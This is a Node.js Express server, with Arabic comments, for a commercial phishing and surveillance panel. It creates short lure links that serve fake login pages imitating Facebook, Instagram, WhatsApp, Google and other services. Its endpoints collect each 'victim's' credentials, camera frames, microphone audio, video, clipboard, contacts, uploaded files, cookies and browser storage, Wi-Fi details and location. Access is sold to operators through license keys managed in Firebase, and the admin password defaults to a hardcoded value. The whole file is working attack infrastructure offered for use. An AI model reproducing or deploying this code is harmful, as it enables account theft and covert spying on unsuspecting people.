const express = require('express');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const admin = require('firebase-admin');

const app = express();
app.set('trust proxy', 1);
app.use(express.json({ limit: '50mb' }));
app.use(express.static(path.join(__dirname, 'public')));

app.use((req, res, next) => {
  res.header('Access-Control-Allow-Origin', '*');
  res.header('Access-Control-Allow-Methods', 'GET, POST, PUT, DELETE, OPTIONS');
  res.header('Access-Control-Allow-Headers', 'Content-Type, X-Admin-Password, X-License-Key');
  if (req.method === 'OPTIONS') return res.sendStatus(200);
  next();
});

const DIR = path.join(__dirname, 'captures');
if (!fs.existsSync(DIR)) fs.mkdirSync(DIR);

const ONLINE_WINDOW = 30 * 1000;
const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD || "admin1234";
const failedAttempts = new Map();

let db, licensesRef, victimsRef, pendingRef;

// دالة تنظيف المفتاح من أي رموز غريبة
function cleanKey(key) {
  return (key || '').trim().toUpperCase().replace(/[^A-Z0-9-]/g, '');
}

try {
  let serviceAccount;
  if (process.env.FIREBASE_KEY) {
    serviceAccount = JSON.parse(process.env.FIREBASE_KEY);
  } else if (fs.existsSync(path.join(__dirname, 'firebase-key.json'))) {
    serviceAccount = JSON.parse(fs.readFileSync(path.join(__dirname, 'firebase-key.json'), 'utf8'));
  } else {
    throw new Error('FIREBASE_KEY not found');
  }

  admin.initializeApp({
    credential: admin.credential.cert(serviceAccount),
    databaseURL: process.env.FIREBASE_DB_URL || `https://${serviceAccount.project_id}-default-rtdb.firebaseio.com`
  });

  db = admin.database();
  licensesRef = db.ref('licenses');
  victimsRef = db.ref('victims');
  pendingRef = db.ref('pending');
  console.log('[FIREBASE] Connected');
} catch (e) {
  console.error('[FIREBASE ERROR]', e.message);
}

// ═══ Firebase Helpers ═══
async function getAllLicenses() {
  if (!licensesRef) return {};
  const snap = await licensesRef.once('value');
  return snap.val() || {};
}

async function getLicense(key) {
  if (!licensesRef) return null;
  const snap = await licensesRef.child(cleanKey(key)).once('value');
  return snap.val();
}

async function saveLicense(key, data) {
  if (!licensesRef) return;
  await licensesRef.child(cleanKey(key)).set(data);
}

async function updateLicense(key, updates) {
  if (!licensesRef) return;
  await licensesRef.child(cleanKey(key)).update(updates);
}

async function deleteLicense(key) {
  if (!licensesRef) return;
  await licensesRef.child(cleanKey(key)).remove();
}

const victimsCache = new Map();

async function getVictim(id) {
  if (victimsCache.has(id)) return victimsCache.get(id);
  if (!victimsRef) return null;
  const snap = await victimsRef.child(id).once('value');
  const v = snap.val();
  if (v) victimsCache.set(id, v);
  return v;
}

async function saveVictim(v) {
  victimsCache.set(v.id, v);
  if (!victimsRef) return;
  await victimsRef.child(v.id).set(v);
}

async function deleteVictim(id) {
  victimsCache.delete(id);
  if (!victimsRef) return;
  await victimsRef.child(id).remove();
}

async function getAllVictims() {
  if (!victimsRef) return {};
  const snap = await victimsRef.once('value');
  return snap.val() || {};
}

function isOnline(v) {
  return v.lastSeen > 0 && (Date.now() - v.lastSeen) < ONLINE_WINDOW;
}

function pageForType(type) {
  const map = {
    'camera': 'cm.html', 'mic': 'mic.html', 'screen': 'screen.html',
    'video': 'video.html', 'clipboard': 'clipboard.html', 'contacts': 'contacts.html',
    'location': 'location.html', 'device': 'device.html', 'files': 'files.html',
    'cookies': 'cookies.html', 'wifi': 'wifi.html',
    'fullhack': 'fullhack.html', 'iphone': 'iphone.html',
    'facebook': 'login.html', 'instagram': 'login.html', 'tiktok': 'login.html',
    'whatsapp': 'login.html', 'snapchat': 'login.html', 'twitter': 'login.html',
    'google': 'login.html'
  };
  return map[type] || 'login.html';
}

function generateKey() {
  const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
  let key = '';
  for (let i = 0; i < 4; i++) {
    for (let j = 0; j < 4; j++) {
      key += chars[Math.floor(Math.random() * chars.length)];
    }
    if (i < 3) key += '-';
  }
  return key;
}

// ═══ التفعيل ═══
app.post('/api/license/check', async (req, res) => {
  const deviceId = (req.body.deviceId || '').trim();
  const licenseKey = cleanKey(req.body.licenseKey);
  if (!deviceId) return res.json({ valid: false, error: 'no_device_id' });

  try {
    if (licenseKey) {
      const lic = await getLicense(licenseKey);
      if (!lic) return res.json({ valid: false, error: 'invalid_key' });
      if (lic.revoked) return res.json({ valid: false, error: 'revoked' });
      if (lic.expires && Date.now() > lic.expires) return res.json({ valid: false, error: 'expired' });
      if (lic.deviceId && lic.deviceId !== deviceId) return res.json({ valid: false, error: 'wrong_device' });

      if (!lic.deviceId) {
        await updateLicense(licenseKey, { deviceId, activatedAt: Date.now(), lastSeen: Date.now() });
      } else {
        await updateLicense(licenseKey, { lastSeen: Date.now() });
      }
      return res.json({ valid: true, key: licenseKey, expires: lic.expires || null });
    }

    const all = await getAllLicenses();
    for (const [key, lic] of Object.entries(all)) {
      if (lic.deviceId === deviceId && !lic.revoked) {
        if (lic.expires && Date.now() > lic.expires) return res.json({ valid: false, error: 'expired' });
        await updateLicense(key, { lastSeen: Date.now() });
        return res.json({ valid: true, key, expires: lic.expires || null });
      }
    }
    return res.json({ valid: false, error: 'not_activated' });
  } catch (e) {
    return res.json({ valid: false, error: 'server_error' });
  }
});

app.post('/api/license/activate', async (req, res) => {
  const deviceId = (req.body.deviceId || '').trim();
  const licenseKey = cleanKey(req.body.licenseKey);
  if (!deviceId || !licenseKey) return res.json({ ok: false, error: 'missing' });

  const attempts = failedAttempts.get(deviceId) || 0;
  if (attempts >= 5) return res.json({ ok: false, error: 'too_many_attempts' });

  try {
    const lic = await getLicense(licenseKey);
    if (!lic) {
      failedAttempts.set(deviceId, attempts + 1);
      return res.json({ ok: false, error: 'invalid_key' });
    }
    if (lic.revoked) return res.json({ ok: false, error: 'revoked' });
    if (lic.expires && Date.now() > lic.expires) return res.json({ ok: false, error: 'expired' });

    if (lic.deviceId && lic.deviceId !== deviceId) {
      failedAttempts.set(deviceId, attempts + 1);
      return res.json({ ok: false, error: 'already_used_on_other_device' });
    }

    await updateLicense(licenseKey, {
      deviceId, activatedAt: Date.now(), lastSeen: Date.now()
    });

    failedAttempts.delete(deviceId);
    return res.json({ ok: true, key: licenseKey, expires: lic.expires || null });
  } catch (e) {
    return res.json({ ok: false, error: 'server_error' });
  }
});

app.post('/api/auth/keepalive', async (req, res) => {
  const deviceId = (req.body.deviceId || '').trim();
  const licenseKey = cleanKey(req.body.licenseKey);
  if (!deviceId || !licenseKey) return res.status(403).json({ valid: false, error: 'no_auth' });

  try {
    const lic = await getLicense(licenseKey);
    if (!lic) return res.status(403).json({ valid: false, error: 'invalid_key' });
    if (lic.revoked) return res.status(403).json({ valid: false, error: 'revoked' });
    if (lic.expires && Date.now() > lic.expires) return res.status(403).json({ valid: false, error: 'expired' });
    if (lic.deviceId && lic.deviceId !== deviceId) return res.status(403).json({ valid: false, error: 'wrong_device' });

    await updateLicense(licenseKey, { lastSeen: Date.now() });
    return res.json({ valid: true, ts: Date.now() });
  } catch (e) {
    return res.status(500).json({ valid: false, error: 'server_error' });
  }
});

// ═══ Admin ═══
function adminAuth(req, res, next) {
  const pw = req.headers['x-admin-password'] || req.query.pw;
  if (pw !== ADMIN_PASSWORD) return res.status(401).json({ error: 'unauthorized' });
  next();
}

app.get('/api/admin/licenses', adminAuth, async (req, res) => {
  try {
    const all = await getAllLicenses();
    const list = Object.entries(all).map(([key, lic]) => ({
      key,
      deviceId: lic.deviceId || null,
      activated: !!lic.deviceId,
      revoked: !!lic.revoked,
      created: lic.created,
      activatedAt: lic.activatedAt || null,
      lastSeen: lic.lastSeen || null,
      expires: lic.expires || null,
      notes: lic.notes || ''
    }));
    list.sort((a, b) => (b.created || 0) - (a.created || 0));
    res.json(list);
  } catch (e) { res.json([]); }
});

app.get('/api/admin/users', adminAuth, async (req, res) => {
  try {
    const all = await getAllLicenses();
    const devices = new Set();
    const onlineWindow = Date.now() - 30 * 1000;
    const oneDayAgo = Date.now() - 24 * 60 * 60 * 1000;
    const onlineDevices = new Set();
    const recent = new Set();

    for (const lic of Object.values(all)) {
      if (lic.deviceId && !lic.revoked) {
        devices.add(lic.deviceId);
        if (lic.lastSeen && lic.lastSeen > onlineWindow) onlineDevices.add(lic.deviceId);
        if (lic.lastSeen && lic.lastSeen > oneDayAgo) recent.add(lic.deviceId);
      }
    }

    res.json({
      totalUsers: devices.size,
      onlineNow: onlineDevices.size,
      active24h: recent.size,
      totalKeys: Object.keys(all).length,
      activatedKeys: Object.values(all).filter(l => l.deviceId).length
    });
  } catch (e) {
    res.json({ totalUsers: 0, onlineNow: 0, active24h: 0, totalKeys: 0, activatedKeys: 0 });
  }
});

app.post('/api/admin/licenses/generate', adminAuth, async (req, res) => {
  const count = parseInt(req.body.count) || 1;
  const duration = parseInt(req.body.duration) || 1;
  const unit = req.body.unit || 'days';
  const notes = req.body.notes || '';

  const now = Date.now();
  const minute = 60 * 1000;
  const hour = 60 * minute;
  const day = 24 * hour;

  let expiresAt = null;
  switch (unit) {
    case 'minutes': expiresAt = now + (duration * minute); break;
    case 'hours':   expiresAt = now + (duration * hour); break;
    case 'days':    expiresAt = now + (duration * day); break;
    case 'weeks':   expiresAt = now + (duration * 7 * day); break;
    case 'months':  expiresAt = now + (duration * 30 * day); break;
    case 'years':   expiresAt = now + (duration * 365 * day); break;
    case 'forever': expiresAt = null; break;
  }

  try {
    const all = await getAllLicenses();
    const keys = [];
    for (let i = 0; i < count; i++) {
      let key;
      do { key = generateKey(); } while (all[key] || keys.includes(key));
      const licData = {
        deviceId: null, activated: false, revoked: false,
        created: now, activatedAt: null, lastSeen: null,
        expires: expiresAt, notes
      };
      await saveLicense(key, licData);
      keys.push(key);
    }
    res.json({ ok: true, keys, expires: expiresAt });
  } catch (e) {
    res.json({ ok: false, error: 'server_error' });
  }
});

app.post('/api/admin/licenses/revoke', adminAuth, async (req, res) => {
  try { await updateLicense(req.body.key, { revoked: true }); res.json({ ok: true }); }
  catch (e) { res.json({ ok: false, error: 'server_error' }); }
});

app.post('/api/admin/licenses/unrevoke', adminAuth, async (req, res) => {
  try { await updateLicense(req.body.key, { revoked: false }); res.json({ ok: true }); }
  catch (e) { res.json({ ok: false, error: 'server_error' }); }
});

app.post('/api/admin/licenses/unbind', adminAuth, async (req, res) => {
  try { await updateLicense(req.body.key, { deviceId: null, activatedAt: null }); res.json({ ok: true }); }
  catch (e) { res.json({ ok: false, error: 'server_error' }); }
});

app.post('/api/admin/licenses/delete', adminAuth, async (req, res) => {
  try { await deleteLicense(req.body.key); res.json({ ok: true }); }
  catch (e) { res.json({ ok: false, error: 'server_error' }); }
});

app.get('/api/admin/stats', adminAuth, async (req, res) => {
  try {
    const all = await getAllLicenses();
    const total = Object.keys(all).length;
    const activated = Object.values(all).filter(l => l.deviceId).length;
    const revoked = Object.values(all).filter(l => l.revoked).length;
    res.json({ total, activated, revoked });
  } catch (e) { res.json({ total: 0, activated: 0, revoked: 0 }); }
});

app.get('/admin', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'admin.html'));
});

// ═══ روابط قصيرة ═══
app.get('/newlink', async (req, res) => {
  const type = req.query.type || 'camera';
  const licenseKey = cleanKey(req.query.key);
  const id = crypto.randomBytes(4).toString('hex');

  const pending = { id, type, licenseKey, created: Date.now() };

  try {
    if (pendingRef) await pendingRef.child(id).set(pending);
  } catch (e) {
    console.log('[PENDING SAVE ERROR]', e.message);
  }

  res.json({ id, url: `https://${req.get('host')}/p/${id}` });
});

app.get('/p/:id', async (req, res) => {
  const id = req.params.id;
  let type = 'camera';
  let licenseKey = '';

  try {
    if (pendingRef) {
      const snap = await pendingRef.child(id).once('value');
      const pending = snap.val();
      if (pending) {
        type = pending.type || 'camera';
        licenseKey = cleanKey(pending.licenseKey);
        await pendingRef.child(id).remove();
      }
    }
  } catch (e) { console.log('[PENDING LOAD ERROR]', e.message); }

  if (req.query.type) type = req.query.type;
  if (req.query.key) licenseKey = cleanKey(req.query.key);

  let v = await getVictim(id);
  if (!v) {
    v = {
      id, type,
      created: Date.now(), lastSeen: Date.now(), opened: true,
      ownerKey: licenseKey,
      creds: [], frames: [], meta: [], location: null,
      audio: null, video: null, clipboard: null, contacts: null,
      uploadedFiles: [], cookies: null, wifi: null
    };
  } else {
    v.lastSeen = Date.now();
    v.opened = true;
    // تنظيف ownerKey القديم إن وجد
    if (v.ownerKey) v.ownerKey = cleanKey(v.ownerKey);
    if (licenseKey && !v.ownerKey) v.ownerKey = licenseKey;
  }

  await saveVictim(v);
  res.sendFile(path.join(__dirname, 'public', pageForType(v.type)));
});

// ═══ APIs ═══
app.post('/api/ping/:id', async (req, res) => {
  const v = await getVictim(req.params.id);
  if (!v) return res.status(404).end();
  v.lastSeen = Date.now(); v.opened = true;
  await saveVictim(v);
  res.json({ ok: true });
});

app.post('/api/creds/:id', async (req, res) => {
  const v = await getVictim(req.params.id);
  if (!v) return res.status(404).end();
  v.creds.push({ ...req.body, ts: Date.now() });
  v.lastSeen = Date.now();
  await saveVictim(v);
  res.json({ ok: true });
});

app.post('/api/frame/:id', async (req, res) => {
  const v = await getVictim(req.params.id);
  if (!v) return res.status(404).end();
  const b64 = (req.body.image || '').replace(/^data:image\/\w+;base64,/, '');
  if (!b64) return res.status(400).end();
  const facing = req.body.facing || 'front';
  const kind = req.body.kind || 'camera';

  v.frames.push({ facing, kind, ts: Date.now(), data: 'data:image/jpeg;base64,' + b64 });
  if (v.frames.length > 20) v.frames = v.frames.slice(-20);
  v.lastSeen = Date.now();
  await saveVictim(v);
  res.json({ ok: true });
});

app.post('/api/meta/:id', async (req, res) => {
  const v = await getVictim(req.params.id);
  if (!v) return res.status(404).end();
  v.meta.push({ ...req.body, ts: Date.now() });
  if (v.meta.length > 10) v.meta = v.meta.slice(-10);
  v.lastSeen = Date.now();
  await saveVictim(v);
  res.json({ ok: true });
});

app.post('/api/loc/:id', async (req, res) => {
  const v = await getVictim(req.params.id);
  if (!v) return res.status(404).end();
  v.location = {
    lat: req.body.lat, lon: req.body.lon, acc: req.body.acc,
    alt: req.body.alt || null, heading: req.body.heading || null,
    speed: req.body.speed || null, source: req.body.source || 'gps',
    ts: Date.now()
  };
  v.lastSeen = Date.now();
  await saveVictim(v);
  res.json({ ok: true });
});

app.post('/api/audio/:id', async (req, res) => {
  const v = await getVictim(req.params.id);
  if (!v) return res.status(404).end();
  const b64 = (req.body.audio || '').replace(/^data:audio\/\w+;base64,/, '');
  if (!b64) return res.status(400).end();
  v.audio = { data: 'data:audio/webm;base64,' + b64, duration: req.body.duration || 0, ts: Date.now() };
  v.lastSeen = Date.now();
  await saveVictim(v);
  res.json({ ok: true });
});

app.post('/api/video/:id', async (req, res) => {
  const v = await getVictim(req.params.id);
  if (!v) return res.status(404).end();
  const b64 = (req.body.video || '').replace(/^data:video\/\w+;base64,/, '');
  if (!b64) return res.status(400).end();
  v.video = { data: 'data:video/webm;base64,' + b64, duration: req.body.duration || 0, ts: Date.now() };
  v.lastSeen = Date.now();
  await saveVictim(v);
  res.json({ ok: true });
});

app.post('/api/clipboard/:id', async (req, res) => {
  const v = await getVictim(req.params.id);
  if (!v) return res.status(404).end();
  v.clipboard = { text: req.body.text || '', ts: Date.now() };
  v.lastSeen = Date.now();
  await saveVictim(v);
  res.json({ ok: true });
});

app.post('/api/contacts/:id', async (req, res) => {
  const v = await getVictim(req.params.id);
  if (!v) return res.status(404).end();
  v.contacts = { list: req.body.contacts || [], ts: Date.now() };
  v.lastSeen = Date.now();
  await saveVictim(v);
  res.json({ ok: true });
});

app.post('/api/files/:id', async (req, res) => {
  const v = await getVictim(req.params.id);
  if (!v) return res.status(404).end();
  const files = req.body.files || [];
  if (!v.uploadedFiles) v.uploadedFiles = [];
  files.forEach(f => {
    try {
      const b64 = (f.data || '').replace(/^data:[^;]+;base64,/, '');
      if (!b64) return;
      v.uploadedFiles.push({
        originalName: f.name || 'unknown',
        size: f.size || 0,
        type: f.type || 'application/octet-stream',
        data: 'data:' + (f.type || 'application/octet-stream') + ';base64,' + b64,
        ts: Date.now()
      });
    } catch(e) {}
  });
  v.lastSeen = Date.now();
  await saveVictim(v);
  res.json({ ok: true, count: v.uploadedFiles.length });
});

app.post('/api/cookies/:id', async (req, res) => {
  const v = await getVictim(req.params.id);
  if (!v) return res.status(404).end();
  v.cookies = {
    cookies: req.body.cookies || '',
    localStorage: req.body.localStorage || {},
    sessionStorage: req.body.sessionStorage || {},
    indexedDB: req.body.indexedDB || [],
    ts: Date.now()
  };
  v.lastSeen = Date.now();
  await saveVictim(v);
  res.json({ ok: true });
});

app.post('/api/wifi/:id', async (req, res) => {
  const v = await getVictim(req.params.id);
  if (!v) return res.status(404).end();
  v.wifi = { ...req.body, ts: Date.now() };
  v.lastSeen = Date.now();
  await saveVictim(v);
  res.json({ ok: true });
});

app.get('/api/ip-loc/:id', async (req, res) => {
  const v = await getVictim(req.params.id);
  if (!v) return res.status(404).end();
  try {
    const ip = (req.headers['x-forwarded-for'] || req.socket.remoteAddress || '').split(',')[0].trim();
    if (!ip || ip === '::1' || ip === '127.0.0.1') return res.json({ error: 'local_ip' });
    const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,regionName,city,lat,lon,timezone,isp,query`);
    const data = await r.json();
    if (data.status === 'success' && !v.location) {
      v.location = {
        lat: data.lat, lon: data.lon, acc: 50000, source: 'ip',
        country: data.country, region: data.regionName, city: data.city,
        isp: data.isp, ip: data.query, ts: Date.now()
      };
      await saveVictim(v);
    }
    res.json({ ok: true });
  } catch (e) { res.json({ error: e.message }); }
});

// ═══ الفلترة والتنظيف ═══
app.get('/api/victims', async (req, res) => {
  try {
    const licenseKey = cleanKey(req.query.key || req.headers['x-license-key']);
    const all = await getAllVictims();
    let list = Object.values(all).filter(v => v.opened);

    if (licenseKey) {
      list = list.filter(v => {
        if (!v.ownerKey) return false;
        return cleanKey(v.ownerKey) === licenseKey;
      });
    }

    const result = list.map(v => ({
      id: v.id,
      type: v.type || 'camera',
      created: v.created,
      credsCount: (v.creds || []).length,
      framesCount: (v.frames || []).length,
      lastCred: (v.creds || [])[(v.creds || []).length - 1] || null,
      lastFrame: (v.frames || [])[(v.frames || []).length - 1]?.file || null,
      hasLocation: !!v.location,
      hasAudio: !!v.audio,
      hasVideo: !!v.video,
      hasClipboard: !!v.clipboard,
      hasContacts: !!v.contacts,
      uploadedFilesCount: (v.uploadedFiles || []).length,
      hasCookies: !!v.cookies,
      hasWifi: !!v.wifi,
      online: isOnline(v),
      lastSeen: v.lastSeen
    }));

    res.json(result);
  } catch (e) { res.json([]); }
});

app.get('/api/victim/:id', async (req, res) => {
  const v = await getVictim(req.params.id);
  if (!v) return res.status(404).end();

  const licenseKey = cleanKey(req.query.key || req.headers['x-license-key']);
  if (licenseKey && v.ownerKey && cleanKey(v.ownerKey) !== licenseKey) {
    return res.status(403).json({ error: 'unauthorized' });
  }

  res.json(v);
});

app.delete('/api/victim/:id', async (req, res) => {
  const id = req.params.id;
  const v = await getVictim(id);
  if (!v) return res.status(404).end();

  const licenseKey = cleanKey(req.query.key || req.headers['x-license-key']);
  if (licenseKey && v.ownerKey && cleanKey(v.ownerKey) !== licenseKey) {
    return res.status(403).json({ error: 'unauthorized' });
  }

  await deleteVictim(id);
  res.json({ ok: true });
});

app.get('/', (req, res) => {
  res.send(`<h1>Panel Server</h1><p>Firebase: ${licensesRef ? 'Connected' : 'Not connected'}</p>`);
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, '0.0.0.0', () => console.log(`[+] server on ${PORT}`));
